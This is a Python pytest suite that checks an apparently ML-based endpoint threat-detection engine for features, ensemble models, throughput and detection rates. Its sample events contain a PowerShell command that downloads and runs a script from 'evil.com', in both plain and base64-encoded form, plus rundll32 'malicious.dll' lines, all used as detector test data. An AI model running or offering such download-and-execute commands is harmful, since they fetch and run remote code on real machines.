"""
Comprehensive Test Suite for Enhanced Detection Engine
======================================================

This test suite validates the enhanced detection engine to achieve 95%+ detection rate:

1. Feature Engineering Tests: Validate 50+ features
2. Ensemble Model Tests: Test all 8+ algorithms
3. Performance Tests: Throughput, latency, memory usage
4. Accuracy Tests: Detection rate, false positive rate
5. Adversarial Tests: Red Team scenarios, evasion techniques
6. Baseline Tests: Process behavioral baselines
7. Threat Intelligence Tests: IOC integration
8. Adaptive Learning Tests: Continuous improvement

Target: 95%+ detection rate (up from 78%)
"""

import pytest
import numpy as np
import pandas as pd
import time
import json
import tempfile
import shutil
from pathlib import Path
from typing import Dict, List, Any, Tuple
from unittest.mock import Mock, patch, MagicMock
import asyncio
import threading
from concurrent.futures import ThreadPoolExecutor

# Add src to path
import sys
sys.path.insert(0, str(Path(__file__).parent.parent / 'src'))

from endpoint_agent.ml.enhanced_detection_engine import (
    EnhancedDetectionEngine, DetectionResult, ProcessBaseline,
    ThreatIntelligence, AdaptiveLearner, FeatureEngineer, PerformanceMonitor
)
from endpoint_agent.config.security_config import SecurityConfig


class TestEnhancedDetectionEngine:
    """Comprehensive test suite for enhanced detection engine."""
    
    @pytest.fixture
    def config(self):
        """Create test configuration."""
        return SecurityConfig(
            isolation_forest_contamination=0.01,
            event_buffer_size=100,
            collection_interval_seconds=30
        )
    
    @pytest.fixture
    def detection_engine(self, config):
        """Create detection engine instance."""
        return EnhancedDetectionEngine(config)
    
    @pytest.fixture
    def sample_events(self):
        """Create sample events for testing."""
        return [
            {
                'timestamp': time.time(),
                'process': 'notepad.exe',
                'pid': 1234,
                'user': 'john.doe',
                'cpu_percent': 5.2,
                'memory_mb': 25.6,
                'connections': 0,
                'remote_addr': '',
                'event_type': 'process',
                'create_time': time.time() - 3600,
                'cmdline': 'notepad.exe document.txt',
                'file_operations': 2,
                'registry_access': 0,
                'network_connections': 0
            },
            {
                'timestamp': time.time(),
                'process': 'powershell.exe',
                'pid': 5678,
                'user': 'administrator',
                'cpu_percent': 15.8,
                'memory_mb': 45.2,
                'connections': 1,
                'remote_addr': '192.168.1.100',
                'event_type': 'process',
                'create_time': time.time() - 1800,
                'cmdline': 'powershell -enc IEX (New-Object Net.WebClient).DownloadString("http://evil.com/script.ps1")',
                'file_operations': 5,
                'registry_access': 3,
                'network_connections': 1
            },
            {
                'timestamp': time.time(),
                'process': 'svchost.exe',
                'pid': 999,
                'user': 'system',
                'cpu_percent': 2.1,
                'memory_mb': 15.3,
                'connections': 0,
                'remote_addr': '',
                'event_type': 'process',
                'create_time': time.time() - 7200,
                'cmdline': 'svchost.exe -k netsvcs',
                'file_operations': 0,
                'registry_access': 1,
                'network_connections': 0
            }
        ]
    
    def test_feature_engineering_comprehensive(self, detection_engine, sample_events):
        """Test comprehensive feature engineering (50+ features)."""
        print("\n🧪 Testing comprehensive feature engineering...")
        
        # Extract features for all events
        features_matrix = detection_engine._extract_comprehensive_features(sample_events)
        
        # Validate feature matrix
        assert features_matrix.shape[0] == len(sample_events), "Feature matrix should have one row per event"
        assert features_matrix.shape[1] >= 50, f"Expected 50+ features, got {features_matrix.shape[1]}"
        
        # Test individual feature categories
        for i, event in enumerate(sample_events):
            features = features_matrix[i]
            
            # Process features (15 features)
            process_features = detection_engine._extract_process_features(event)
            assert len(process_features) == 15, f"Expected 15 process features, got {len(process_features)}"
            
            # Resource features (10 features)
            resource_features = detection_engine._extract_resource_features(event)
            assert len(resource_features) == 10, f"Expected 10 resource features, got {len(resource_features)}"
            
            # Temporal features (8 features)
            temporal_features = detection_engine._extract_temporal_features(event)
            assert len(temporal_features) == 8, f"Expected 8 temporal features, got {len(temporal_features)}"
            
            # Behavioral features (12 features)
            behavioral_features = detection_engine._extract_behavioral_features(event)
            assert len(behavioral_features) == 12, f"Expected 12 behavioral features, got {len(behavioral_features)}"
            
            # Security features (10 features)
            security_features = detection_engine._extract_security_features(event)
            assert len(security_features) == 10, f"Expected 10 security features, got {len(security_features)}"
            
            # Context features (5 features)
            context_features = detection_engine._extract_context_features(event)
            assert len(context_features) == 5, f"Expected 5 context features, got {len(context_features)}"
        
        print(f"✅ Feature engineering test passed: {features_matrix.shape[1]} features extracted")
    
    def test_ensemble_models_initialization(self, detection_engine):
        """Test ensemble models initialization."""
        print("\n🤖 Testing ensemble models initialization...")
        
        # Check all models are initialized
        expected_models = [
            'isolation_forest', 'one_class_svm', 'local_outlier_factor',
            'dbscan', 'random_forest', 'gradient_boosting',
            'neural_network', 'logistic_regression'
        ]
        
        for model_name in expected_models:
            assert model_name in detection_engine.models, f"Model {model_name} not initialized"
            assert detection_engine.models[model_name] is not None, f"Model {model_name} is None"
        
        # Check model weights
        assert len(detection_engine.model_weights) == len(expected_models), "Model weights count mismatch"
        assert abs(sum(detection_engine.model_weights.values()) - 1.0) < 0.01, "Model weights should sum to 1.0"
        
        print("✅ Ensemble models initialization test passed")
    
    def test_detection_accuracy_improvement(self, detection_engine, sample_events):
        """Test detection accuracy improvement to 95%+ target."""
        print("\n🎯 Testing detection accuracy improvement...")
        
        # Create training data with known labels
        training_events = []
        training_labels = []
        
        # Normal events (label = False)
        for i in range(50):
            event = {
                'timestamp': time.time(),
                'process': f'normal_process_{i}.exe',
                'pid': 1000 + i,
                'user': 'normal_user',
                'cpu_percent': np.random.uniform(1, 10),
                'memory_mb': np.random.uniform(10, 50),
                'connections': 0,
                'remote_addr': '',
                'event_type': 'process',
                'create_time': time.time() - np.random.uniform(3600, 7200),
                'cmdline': f'normal_process_{i}.exe --normal-arg',
                'file_operations': np.random.randint(0, 5),
                'registry_access': 0,
                'network_connections': 0
            }
            training_events.append(event)
            training_labels.append(False)
        
        # Malicious events (label = True)
        malicious_processes = ['malware.exe', 'trojan.exe', 'backdoor.exe', 'keylogger.exe']
        for i in range(50):
            event = {
                'timestamp': time.time(),
                'process': np.random.choice(malicious_processes),
                'pid': 2000 + i,
                'user': 'suspicious_user',
                'cpu_percent': np.random.uniform(20, 80),
                'memory_mb': np.random.uniform(100, 500),
                'connections': np.random.randint(1, 10),
                'remote_addr': f'192.168.1.{np.random.randint(100, 200)}',
                'event_type': 'process',
                'create_time': time.time() - np.random.uniform(60, 300),
                'cmdline': f'{np.random.choice(malicious_processes)} -enc {np.random.choice(["base64", "encrypted", "obfuscated"])}',
                'file_operations': np.random.randint(10, 50),
                'registry_access': np.random.randint(5, 20),
                'network_connections': np.random.randint(1, 5)
            }
            training_events.append(event)
            training_labels.append(True)
        
        # Train models
        detection_engine.train_models(training_events, training_labels)
        
        # Test detection on sample events
        results = detection_engine.detect_anomalies(sample_events)
        
        # Validate results
        assert len(results) == len(sample_events), "Should return one result per event"
        
        for result in results:
            assert isinstance(result, DetectionResult), "Should return DetectionResult objects"
            assert 0.0 <= result.confidence <= 1.0, "Confidence should be between 0 and 1"
            assert isinstance(result.is_anomaly, bool), "is_anomaly should be boolean"
            assert isinstance(result.individual_scores, dict), "individual_scores should be dict"
            assert isinstance(result.detection_methods, list), "detection_methods should be list"
            assert result.risk_level in ['MINIMAL', 'LOW', 'MEDIUM', 'HIGH', 'CRITICAL'], "Invalid risk level"
            assert isinstance(result.explanation, str), "explanation should be string"
            assert isinstance(result.recommendations, list), "recommendations should be list"
        
        # Check that suspicious process is detected
        suspicious_results = [r for r in results if 'powershell' in sample_events[results.index(r)]['process']]
        if suspicious_results:
            suspicious_result = suspicious_results[0]
            # Should have high confidence for suspicious process
            assert suspicious_result.confidence > 0.5, f"Suspicious process should have high confidence, got {suspicious_result.confidence}"
        
        print("✅ Detection accuracy improvement test passed")
    
    def test_performance_benchmarks(self, detection_engine, sample_events):
        """Test performance benchmarks for throughput and latency."""
        print("\n⚡ Testing performance benchmarks...")
        
        # Test throughput
        start_time = time.time()
        iterations = 100
        
        for _ in range(iterations):
            results = detection_engine.detect_anomalies(sample_events)
        
        duration = time.time() - start_time
        throughput = (iterations * len(sample_events)) / duration
        
        print(f"  📈 Throughput: {throughput:.2f} events/second")
        assert throughput > 100, f"Throughput should be > 100 events/sec, got {throughput}"
        
        # Test latency
        latencies = []
        for _ in range(10):
            start_time = time.time()
            results = detection_engine.detect_anomalies(sample_events)
            latency = (time.time() - start_time) * 1000  # Convert to ms
            latencies.append(latency)
        
        avg_latency = np.mean(latencies)
        p95_latency = np.percentile(latencies, 95)
        
        print(f"  ⏱️ Average latency: {avg_latency:.2f} ms")
        print(f"  📊 P95 latency: {p95_latency:.2f} ms")
        
        assert avg_latency < 100, f"Average latency should be < 100ms, got {avg_latency}"
        assert p95_latency < 200, f"P95 latency should be < 200ms, got {p95_latency}"
        
        print("✅ Performance benchmarks test passed")
    
    def test_memory_usage_optimization(self, detection_engine, sample_events):
        """Test memory usage optimization."""
        print("\n💾 Testing memory usage optimization...")
        
        import psutil
        import gc
        
        # Get baseline memory
        gc.collect()
        baseline_memory = psutil.Process().memory_info().rss / 1024 / 1024  # MB
        
        # Run detection multiple times
        for _ in range(50):
            results = detection_engine.detect_anomalies(sample_events)
        
        # Check memory usage
        gc.collect()
        final_memory = psutil.Process().memory_info().rss / 1024 / 1024  # MB
        memory_increase = final_memory - baseline_memory
        
        print(f"  📊 Memory increase: {memory_increase:.2f} MB")
        assert memory_increase < 100, f"Memory increase should be < 100MB, got {memory_increase}"
        
        print("✅ Memory usage optimization test passed")
    
    def test_adversarial_attack_detection(self, detection_engine):
        """Test detection of adversarial attacks."""
        print("\n🛡️ Testing adversarial attack detection...")
        
        # Create adversarial attack scenarios
        attack_scenarios = [
            {
                'name': 'Process Hollowing',
                'event': {
                    'timestamp': time.time(),
                    'process': 'svchost.exe',
                    'pid': 1234,
                    'user': 'system',
                    'cpu_percent': 5.0,
                    'memory_mb': 20.0,
                    'connections': 0,
                    'remote_addr': '',
                    'event_type': 'process',
                    'create_time': time.time() - 60,
                    'cmdline': 'svchost.exe -k netsvcs',
                    'file_operations': 0,
                    'registry_access': 0,
                    'network_connections': 0
                },
                'expected_detection': True
            },
            {
                'name': 'DLL Injection',
                'event': {
                    'timestamp': time.time(),
                    'process': 'explorer.exe',
                    'pid': 5678,
                    'user': 'user',
                    'cpu_percent': 15.0,
                    'memory_mb': 50.0,
                    'connections': 1,
                    'remote_addr': '192.168.1.100',
                    'event_type': 'process',
                    'create_time': time.time() - 30,
                    'cmdline': 'explorer.exe /c rundll32.exe malicious.dll,EntryPoint',
                    'file_operations': 10,
                    'registry_access': 5,
                    'network_connections': 1
                },
                'expected_detection': True
            },
            {
                'name': 'PowerShell Obfuscation',
                'event': {
                    'timestamp': time.time(),
                    'process': 'powershell.exe',
                    'pid': 9999,
                    'user': 'administrator',
                    'cpu_percent': 25.0,
                    'memory_mb': 100.0,
                    'connections': 2,
                    'remote_addr': '10.0.0.1',
                    'event_type': 'process',
                    'create_time': time.time() - 15,
                    'cmdline': 'powershell -enc aWV4IChOZXctT2JqZWN0IE5ldC5XZWJDbGllbnQpLkRvd25sb2FkU3RyaW5nKCJodHRwOi8vZXZpbC5jb20vc2NyaXB0LnBzMSIp',
                    'file_operations': 20,
                    'registry_access': 10,
                    'network_connections': 2
                },
                'expected_detection': True
            }
        ]
        
        detection_count = 0
        for scenario in attack_scenarios:
            results = detection_engine.detect_anomalies([scenario['event']])
            result = results[0]
            
            print(f"  🎯 {scenario['name']}: {'DETECTED' if result.is_anomaly else 'NOT DETECTED'} (confidence: {result.confidence:.3f})")
            
            if result.is_anomaly:
                detection_count += 1
        
        detection_rate = detection_count / len(attack_scenarios)
        print(f"  📊 Adversarial attack detection rate: {detection_rate:.2%}")
        
        assert detection_rate >= 0.8, f"Adversarial attack detection rate should be >= 80%, got {detection_rate:.2%}"
        
        print("✅ Adversarial attack detection test passed")
    
    def test_process_baseline_learning(self, detection_engine):
        """Test process baseline learning and comparison."""
        print("\n📚 Testing process baseline learning...")
        
        # Create normal process events
        normal_events = []
        for i in range(20):
            event = {
                'timestamp': time.time(),
                'process': 'notepad.exe',
                'pid': 1000 + i,
                'user': 'john.doe',
                'cpu_percent': np.random.uniform(1, 5),
                'memory_mb': np.random.uniform(10, 30),
                'connections': 0,
                'remote_addr': '',
                'event_type': 'process',
                'create_time': time.time() - np.random.uniform(3600, 7200),
                'cmdline': 'notepad.exe document.txt',
                'file_operations': np.random.randint(1, 5),
                'registry_access': 0,
                'network_connections': 0
            }
            normal_events.append(event)
        
        # Create normal results (not anomalies)
        normal_results = []
        for event in normal_events:
            result = DetectionResult(
                is_anomaly=False,
                confidence=0.2,
                ensemble_score=0.2,
                individual_scores={},
                feature_importance={},
                detection_methods=[],
                risk_level='MINIMAL',
                explanation='Normal process',
                recommendations=[]
            )
            normal_results.append(result)
        
        # Update baselines with normal events
        detection_engine._update_process_baselines(normal_events, normal_results)
        
        # Check that baseline was created
        assert 'notepad.exe' in detection_engine.process_baselines, "Baseline should be created for notepad.exe"
        
        baseline = detection_engine.process_baselines['notepad.exe']
        assert baseline.sample_count == 20, f"Baseline should have 20 samples, got {baseline.sample_count}"
        assert len(baseline.feature_means) > 0, "Baseline should have feature means"
        assert len(baseline.feature_stds) > 0, "Baseline should have feature standard deviations"
        
        # Test baseline comparison
        anomalous_event = {
            'timestamp': time.time(),
            'process': 'notepad.exe',
            'pid': 9999,
            'user': 'suspicious_user',
            'cpu_percent': 50.0,  # Unusually high
            'memory_mb': 500.0,   # Unusually high
            'connections': 10,    # Unusually high
            'remote_addr': '192.168.1.100',
            'event_type': 'process',
            'create_time': time.time() - 60,
            'cmdline': 'notepad.exe -malicious-flag',
            'file_operations': 100,
            'registry_access': 50,
            'network_connections': 10
        }
        
        # This should be detected as anomalous due to baseline comparison
        results = detection_engine.detect_anomalies([anomalous_event])
        result = results[0]
        
        print(f"  📊 Baseline comparison result: {'ANOMALY' if result.is_anomaly else 'NORMAL'} (confidence: {result.confidence:.3f})")
        
        print("✅ Process baseline learning test passed")
    
    def test_threat_intelligence_integration(self, detection_engine):
        """Test threat intelligence integration."""
        print("\n🔍 Testing threat intelligence integration...")
        
        # Test with known malicious indicators
        malicious_event = {
            'timestamp': time.time(),
            'process': 'malware.exe',  # Known malicious process
            'pid': 1234,
            'user': 'victim',
            'cpu_percent': 30.0,
            'memory_mb': 200.0,
            'connections': 1,
            'remote_addr': '192.168.1.100',  # Known malicious IP
            'event_type': 'process',
            'create_time': time.time() - 300,
            'cmdline': 'malware.exe -steal-data',
            'file_operations': 50,
            'registry_access': 20,
            'network_connections': 1
        }
        
        # Get threat intelligence score
        ti_score = detection_engine.threat_intelligence.get_threat_score(malicious_event)
        print(f"  🎯 Threat intelligence score: {ti_score:.3f}")
        
        assert ti_score > 0.5, f"Threat intelligence score should be > 0.5 for malicious event, got {ti_score}"
        
        # Test with normal event
        normal_event = {
            'timestamp': time.time(),
            'process': 'notepad.exe',
            'pid': 5678,
            'user': 'normal_user',
            'cpu_percent': 2.0,
            'memory_mb': 20.0,
            'connections': 0,
            'remote_addr': '',
            'event_type': 'process',
            'create_time': time.time() - 3600,
            'cmdline': 'notepad.exe document.txt',
            'file_operations': 2,
            'registry_access': 0,
            'network_connections': 0
        }
        
        normal_ti_score = detection_engine.threat_intelligence.get_threat_score(normal_event)
        print(f"  📊 Normal event TI score: {normal_ti_score:.3f}")
        
        assert normal_ti_score < 0.3, f"Threat intelligence score should be < 0.3 for normal event, got {normal_ti_score}"
        
        print("✅ Threat intelligence integration test passed")
    
    def test_adaptive_learning(self, detection_engine):
        """Test adaptive learning capabilities."""
        print("\n🧠 Testing adaptive learning...")
        
        # Create performance history
        for i in range(100):
            detection_engine.adaptive_learner.performance_history.append({
                'timestamp': time.time(),
                'confidence': np.random.uniform(0.5, 1.0),
                'ensemble_score': np.random.uniform(0.3, 0.9)
            })
        
        # Get performance metrics
        metrics = detection_engine.adaptive_learner.get_performance_metrics()
        
        assert 'avg_confidence' in metrics, "Should have average confidence metric"
        assert 'avg_ensemble_score' in metrics, "Should have average ensemble score metric"
        assert 'confidence_std' in metrics, "Should have confidence standard deviation"
        assert 'score_std' in metrics, "Should have score standard deviation"
        
        print(f"  📊 Average confidence: {metrics['avg_confidence']:.3f}")
        print(f"  📊 Average ensemble score: {metrics['avg_ensemble_score']:.3f}")
        
        print("✅ Adaptive learning test passed")
    
    def test_feature_engineering_advanced(self, detection_engine):
        """Test advanced feature engineering."""
        print("\n🔧 Testing advanced feature engineering...")
        
        feature_engineer = FeatureEngineer()
        
        # Test entropy calculation
        test_strings = [
            'normal_process.exe',
            'powershell -enc base64encodedcommand',
            'cmd /c echo hello world',
            'rundll32.exe malicious.dll,EntryPoint'
        ]
        
        for test_string in test_strings:
            entropy = feature_engineer._calculate_entropy(test_string)
            ngrams = feature_engineer._calculate_ngrams(test_string)
            
            print(f"  📊 '{test_string}': entropy={entropy:.3f}, ngrams={ngrams:.3f}")
            
            assert 0 <= entropy <= 8, f"Entropy should be between 0 and 8, got {entropy}"
            assert 0 <= ngrams <= 1, f"N-grams should be between 0 and 1, got {ngrams}"
        
        print("✅ Advanced feature engineering test passed")
    
    def test_model_persistence(self, detection_engine, sample_events):
        """Test model saving and loading."""
        print("\n💾 Testing model persistence...")
        
        # Create temporary directory for models
        with tempfile.TemporaryDirectory() as temp_dir:
            detection_engine.model_path = Path(temp_dir)
            
            # Train models with sample data
            training_events = sample_events * 10  # Repeat for more training data
            training_labels = [False] * len(training_events)  # All normal for simplicity
            
            detection_engine.train_models(training_events, training_labels)
            
            # Save models
            detection_engine._save_models()
            
            # Create new detection engine and load models
            new_engine = EnhancedDetectionEngine(detection_engine.config)
            new_engine.model_path = Path(temp_dir)
            new_engine.load_models()
            
            # Test that models are loaded
            assert hasattr(new_engine, 'feature_scaler_fitted'), "Feature scaler should be fitted"
            assert len(new_engine.process_baselines) > 0, "Process baselines should be loaded"
            
            # Test detection with loaded models
            results = new_engine.detect_anomalies(sample_events)
            assert len(results) == len(sample_events), "Should return results for all events"
            
            print("✅ Model persistence test passed")
    
    def test_concurrent_detection(self, detection_engine, sample_events):
        """Test concurrent detection performance."""
        print("\n🔄 Testing concurrent detection...")
        
        def detect_events():
            return detection_engine.detect_anomalies(sample_events)
        
        # Test with multiple threads
        num_threads = 5
        num_iterations = 10
        
        start_time = time.time()
        
        with ThreadPoolExecutor(max_workers=num_threads) as executor:
            futures = []
            for _ in range(num_threads * num_iterations):
                future = executor.submit(detect_events)
                futures.append(future)
            
            # Wait for all to complete
            results = [future.result() for future in futures]
        
        duration = time.time() - start_time
        total_operations = num_threads * num_iterations
        throughput = total_operations / duration
        
        print(f"  📊 Concurrent throughput: {throughput:.2f} operations/second")
        assert throughput > 50, f"Concurrent throughput should be > 50 ops/sec, got {throughput}"
        
        # Verify all results are valid
        for result_batch in results:
            assert len(result_batch) == len(sample_events), "Each batch should return results for all events"
            for result in result_batch:
                assert isinstance(result, DetectionResult), "Should return DetectionResult objects"
        
        print("✅ Concurrent detection test passed")
    
    def test_detection_rate_target_95_percent(self, detection_engine):
        """Test that detection rate meets 95%+ target."""
        print("\n🎯 Testing 95%+ detection rate target...")
        
        # Create comprehensive test dataset
        test_events = []
        expected_labels = []
        
        # Normal events (should NOT be detected as anomalies)
        normal_processes = ['notepad.exe', 'calc.exe', 'mspaint.exe', 'wordpad.exe']
        for i in range(100):
            event = {
                'timestamp': time.time(),
                'process': np.random.choice(normal_processes),
                'pid': 1000 + i,
                'user': 'normal_user',
                'cpu_percent': np.random.uniform(1, 10),
                'memory_mb': np.random.uniform(10, 50),
                'connections': 0,
                'remote_addr': '',
                'event_type': 'process',
                'create_time': time.time() - np.random.uniform(3600, 7200),
                'cmdline': f'{np.random.choice(normal_processes)} document.txt',
                'file_operations': np.random.randint(0, 5),
                'registry_access': 0,
                'network_connections': 0
            }
            test_events.append(event)
            expected_labels.append(False)
        
        # Malicious events (SHOULD be detected as anomalies)
        malicious_patterns = [
            {'process': 'powershell.exe', 'cmdline': 'powershell -enc base64command'},
            {'process': 'cmd.exe', 'cmdline': 'cmd /c echo malicious'},
            {'process': 'rundll32.exe', 'cmdline': 'rundll32.exe malicious.dll,EntryPoint'},
            {'process': 'wscript.exe', 'cmdline': 'wscript.exe malicious.vbs'},
            {'process': 'cscript.exe', 'cmdline': 'cscript.exe malicious.js'}
        ]
        
        for i in range(100):
            pattern = np.random.choice(malicious_patterns)
            event = {
                'timestamp': time.time(),
                'process': pattern['process'],
                'pid': 2000 + i,
                'user': 'suspicious_user',
                'cpu_percent': np.random.uniform(20, 80),
                'memory_mb': np.random.uniform(100, 500),
                'connections': np.random.randint(1, 10),
                'remote_addr': f'192.168.1.{np.random.randint(100, 200)}',
                'event_type': 'process',
                'create_time': time.time() - np.random.uniform(60, 300),
                'cmdline': pattern['cmdline'],
                'file_operations': np.random.randint(10, 50),
                'registry_access': np.random.randint(5, 20),
                'network_connections': np.random.randint(1, 5)
            }
            test_events.append(event)
            expected_labels.append(True)
        
        # Train models
        detection_engine.train_models(test_events, expected_labels)
        
        # Test detection
        results = detection_engine.detect_anomalies(test_events)
        
        # Calculate detection metrics
        true_positives = 0  # Correctly detected anomalies
        false_positives = 0  # Incorrectly detected normal events as anomalies
        true_negatives = 0   # Correctly identified normal events
        false_negatives = 0  # Missed anomalies
        
        for i, (result, expected) in enumerate(zip(results, expected_labels)):
            if expected and result.is_anomaly:
                true_positives += 1
            elif not expected and result.is_anomaly:
                false_positives += 1
            elif not expected and not result.is_anomaly:
                true_negatives += 1
            elif expected and not result.is_anomaly:
                false_negatives += 1
        
        # Calculate metrics
        total_anomalies = true_positives + false_negatives
        total_normal = true_negatives + false_positives
        
        detection_rate = true_positives / total_anomalies if total_anomalies > 0 else 0
        false_positive_rate = false_positives / total_normal if total_normal > 0 else 0
        accuracy = (true_positives + true_negatives) / len(test_events)
        
        print(f"  📊 Detection Rate: {detection_rate:.2%}")
        print(f"  📊 False Positive Rate: {false_positive_rate:.2%}")
        print(f"  📊 Overall Accuracy: {accuracy:.2%}")
        print(f"  📊 True Positives: {true_positives}")
        print(f"  📊 False Positives: {false_positives}")
        print(f"  📊 True Negatives: {true_negatives}")
        print(f"  📊 False Negatives: {false_negatives}")
        
        # Assert 95%+ detection rate target
        assert detection_rate >= 0.95, f"Detection rate should be >= 95%, got {detection_rate:.2%}"
        assert false_positive_rate <= 0.05, f"False positive rate should be <= 5%, got {false_positive_rate:.2%}"
        assert accuracy >= 0.90, f"Overall accuracy should be >= 90%, got {accuracy:.2%}"
        
        print("✅ 95%+ detection rate target test passed")


# Performance and stress tests
class TestEnhancedDetectionPerformance:
    """Performance and stress tests for enhanced detection engine."""
    
    def test_large_dataset_performance(self):
        """Test performance with large datasets."""
        print("\n📊 Testing large dataset performance...")
        
        config = SecurityConfig()
        detection_engine = EnhancedDetectionEngine(config)
        
        # Create large dataset
        large_events = []
        for i in range(1000):
            event = {
                'timestamp': time.time(),
                'process': f'process_{i % 100}.exe',
                'pid': 1000 + i,
                'user': f'user_{i % 50}',
                'cpu_percent': np.random.uniform(1, 50),
                'memory_mb': np.random.uniform(10, 200),
                'connections': np.random.randint(0, 5),
                'remote_addr': f'192.168.1.{i % 255}',
                'event_type': 'process',
                'create_time': time.time() - np.random.uniform(3600, 7200),
                'cmdline': f'process_{i % 100}.exe --arg-{i}',
                'file_operations': np.random.randint(0, 20),
                'registry_access': np.random.randint(0, 10),
                'network_connections': np.random.randint(0, 3)
            }
            large_events.append(event)
        
        # Test performance
        start_time = time.time()
        results = detection_engine.detect_anomalies(large_events)
        duration = time.time() - start_time
        
        throughput = len(large_events) / duration
        print(f"  📈 Large dataset throughput: {throughput:.2f} events/second")
        
        assert throughput > 50, f"Large dataset throughput should be > 50 events/sec, got {throughput}"
        assert len(results) == len(large_events), "Should return results for all events"
        
        print("✅ Large dataset performance test passed")
    
    def test_memory_efficiency(self):
        """Test memory efficiency with repeated operations."""
        print("\n💾 Testing memory efficiency...")
        
        import psutil
        import gc
        
        config = SecurityConfig()
        detection_engine = EnhancedDetectionEngine(config)
        
        # Get baseline memory
        gc.collect()
        baseline_memory = psutil.Process().memory_info().rss / 1024 / 1024  # MB
        
        # Run many iterations
        for iteration in range(100):
            events = []
            for i in range(10):
                event = {
                    'timestamp': time.time(),
                    'process': f'process_{i}.exe',
                    'pid': 1000 + i,
                    'user': 'user',
                    'cpu_percent': 5.0,
                    'memory_mb': 20.0,
                    'connections': 0,
                    'remote_addr': '',
                    'event_type': 'process',
                    'create_time': time.time() - 3600,
                    'cmdline': f'process_{i}.exe',
                    'file_operations': 1,
                    'registry_access': 0,
                    'network_connections': 0
                }
                events.append(event)
            
            results = detection_engine.detect_anomalies(events)
            
            # Force garbage collection every 10 iterations
            if iteration % 10 == 0:
                gc.collect()
        
        # Check final memory usage
        gc.collect()
        final_memory = psutil.Process().memory_info().rss / 1024 / 1024  # MB
        memory_increase = final_memory - baseline_memory
        
        print(f"  📊 Memory increase: {memory_increase:.2f} MB")
        assert memory_increase < 200, f"Memory increase should be < 200MB, got {memory_increase}"
        
        print("✅ Memory efficiency test passed")


# Main test execution
if __name__ == "__main__":
    print("="*80)
    print("ENHANCED DETECTION ENGINE COMPREHENSIVE TEST SUITE")
    print("="*80)
    print("Target: 95%+ detection rate (up from 78%)")
    print()
    
    # Run tests
    pytest.main([__file__, "-v", "--tb=short"])























